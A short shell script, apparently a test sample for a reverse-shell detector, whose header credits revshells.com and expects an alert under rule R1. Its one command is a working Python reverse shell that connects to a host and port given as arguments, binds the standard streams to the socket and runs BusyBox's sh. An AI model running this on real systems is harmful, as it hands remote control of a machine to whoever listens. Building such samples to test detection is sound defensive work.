#!/bin/sh
# @file busybox-sh.sh
# @brief Python connects and becomes the shell that BusyBox carries inside, which is the shell of small systems; the process is named busybox.
# @author Santiago Caicedo
#
# source: revshells.com, Python #1, with the shell of BusyBox
# mode: reverse-tcp
# needs: python3 busybox
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import os,socket,sys
s=socket.create_connection((sys.argv[1],int(sys.argv[2])))
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
os.execvp("busybox",["busybox","sh"])' "$1" "$2"
